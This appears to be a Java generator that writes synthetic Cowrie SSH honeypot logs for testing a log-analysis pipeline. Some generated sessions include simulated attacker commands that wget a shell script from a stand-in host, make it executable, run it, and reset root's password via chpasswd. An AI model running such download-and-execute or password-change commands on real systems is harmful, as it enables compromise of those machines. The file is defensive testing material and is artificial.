package com.tkrcet.honeygraph;

import java.io.BufferedWriter;
import java.io.IOException;
import java.io.OutputStreamWriter;
import java.io.Writer;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.Comparator;
import java.util.List;
import java.util.Locale;
import java.util.PriorityQueue;
import java.util.Random;

/**
 * Deterministic, interleaved Cowrie-format test data. It is artificial: it exercises the pipeline and
 * says nothing about real attacker behaviour.
 *
 * <p>Large files for load testing: {@code CowrieTestData.main(new String[]{"out.jsonl", "300000"})}.
 */
public final class CowrieTestData {

    /** Used as the password in every login event; no output of the platform may contain it. */
    public static final String PASSWORD_MARKER = "Zz-password-marker-Zz";

    private static final DateTimeFormatter TS = DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss.SSSSSS");
    private static final String[] CLIENTS = {"SSH-2.0-Go", "SSH-2.0-libssh2_1.9.0", "SSH-2.0-OpenSSH_7.4",
            "SSH-2.0-PUTTY", "SSH-2.0-paramiko_2.7.1", "SSH-2.0-libssh_0.9.6"};
    private static final String[] NOISE_COMMANDS = {"uname -a", "ls", "whoami", "id", "uptime"};

    private CowrieTestData() {
    }

    private record Line(long order, long sequence, String json) {
    }

    private record Event(long offset, String fields) {
    }

    public static long write(Path file, int sessions, long seed) throws IOException {
        Random random = new Random(seed);
        PriorityQueue<Line> pending = new PriorityQueue<>(
                Comparator.comparingLong(Line::order).thenComparingLong(Line::sequence));
        LocalDateTime start = LocalDateTime.of(2025, 6, 27, 0, 0);
        long written = 0;
        long sequence = 0;
        Files.createDirectories(file.toAbsolutePath().getParent());
        try (Writer out = new BufferedWriter(
                new OutputStreamWriter(Files.newOutputStream(file), StandardCharsets.UTF_8))) {
            for (int i = 0; i < sessions; i++) {
                // sessions start in order, their events overlap
                long begin = (long) (i * (86_000_000.0 / Math.max(1, sessions)));
                for (Event event : session(i, random)) {
                    long at = begin + event.offset();
                    String json = "{\"ts\":\"" + TS.format(start.plusNanos(at * 1_000_000)) + "\"," + event.fields()
                            + "}";
                    pending.add(new Line(at, sequence++, json));
                }
                while (!pending.isEmpty() && pending.peek().order() <= begin) {
                    out.write(pending.poll().json());
                    out.write('\n');
                    written++;
                }
            }
            while (!pending.isEmpty()) {
                out.write(pending.poll().json());
                out.write('\n');
                written++;
            }
        }
        return written;
    }

    private static List<Event> session(int index, Random random) {
        String id = String.format("%012x", 0x1000000L + index);
        String sensor = "cowrie-test-" + (index % 3);
        // one session in twelve belongs to one of several small tool families
        boolean family = index % 12 == 0;
        int member = index / 12;
        int tool = member % 4;
        int cluster = member / 80;
        String source = "198.51." + random.nextInt(100) + "." + (1 + random.nextInt(250));
        String hassh = family ? hex("family" + tool + "-" + cluster, 32) : hex("common" + random.nextInt(5), 32);
        String client = family ? CLIENTS[tool % 2] : CLIENTS[random.nextInt(CLIENTS.length)];
        String honeypot = "10.0.0." + (index % 3 + 1);
        String base = "\"session\":\"" + id + "\",\"sensor\":\"" + sensor + "\",\"honeypot_ip\":\"" + honeypot
                + "\",\"src_ip\":\"" + source + "\",\"group\":1";
        List<Event> events = new ArrayList<>();
        long t = 0;
        add(events, t, base, "cowrie.session.connect", "\"dst_ip\":\"" + honeypot
                + "\",\"dst_port\":2222,\"src_port\":" + (20000 + random.nextInt(40000)) + ",\"protocol\":\"ssh\"");
        add(events, t += 40, base, "cowrie.client.version", "\"version\":\"" + client + "\"");
        add(events, t += 40, base, "cowrie.client.kex", "\"hassh\":\"" + hassh + "\"");
        if (family || random.nextInt(10) < 7) {
            int failures = random.nextInt(3);
            for (int k = 0; k < failures; k++) {
                add(events, t += 300, base, "cowrie.login.failed",
                        "\"username\":\"root\",\"password\":\"" + PASSWORD_MARKER + k + "\"");
            }
            add(events, t += 300, base, "cowrie.login.success",
                    "\"username\":\"root\",\"password\":\"" + PASSWORD_MARKER + "\"");
            if (family) {
                String host = "203.0.113." + (tool * 10 + cluster % 10 + 1);
                String name = "tool" + tool + "-" + cluster;
                command(events, t += 500, base, "cat /proc/cpuinfo | grep " + name);
                command(events, t += 500, base, "cd /tmp; wget http://" + host + "/" + name + ".sh");
                command(events, t += 500, base, "chmod +x " + name + ".sh; sh " + name + ".sh");
                command(events, t += 500, base, "echo \\\"root:" + PASSWORD_MARKER + "\\\"|chpasswd");
                add(events, t += 500, base, "cowrie.session.file_download", "\"url\":\"http://" + host + "/" + name
                        + ".sh\",\"shasum\":\"" + hex("payload" + name, 64) + "\"");
            } else if (random.nextInt(4) == 0) {
                command(events, t += 500, base, NOISE_COMMANDS[random.nextInt(NOISE_COMMANDS.length)]);
            }
        }
        add(events, t += 200, base, "cowrie.log.closed", "\"shasum\":\"" + hex("tty" + (index % 40), 64) + "\"");
        // a few sessions never close, so end-of-file finalisation is exercised
        if (index % 50 != 7) {
            add(events, t + 100, base, "cowrie.session.closed", "\"duration\":2.5");
        }
        return events;
    }

    private static void command(List<Event> events, long at, String base, String input) {
        add(events, at, base, "cowrie.command.input", "\"input\":\"" + input + "\"");
    }

    private static void add(List<Event> events, long at, String base, String eventId, String extra) {
        events.add(new Event(at, base + ",\"eventid\":\"" + eventId + "\"," + extra));
    }

    private static String hex(String seed, int length) {
        Random r = new Random(seed.hashCode() * 31L + length);
        StringBuilder s = new StringBuilder(length);
        while (s.length() < length) {
            s.append(Integer.toHexString(r.nextInt(16)).toLowerCase(Locale.ROOT));
        }
        return s.toString();
    }

    public static void main(String[] args) throws IOException {
        Path file = Path.of(args.length > 0 ? args[0] : "cowrie-test.jsonl");
        int sessions = args.length > 1 ? Integer.parseInt(args[1]) : 5_000;
        System.out.println(write(file, sessions, 42) + " events written to " + file.toAbsolutePath());
    }
}
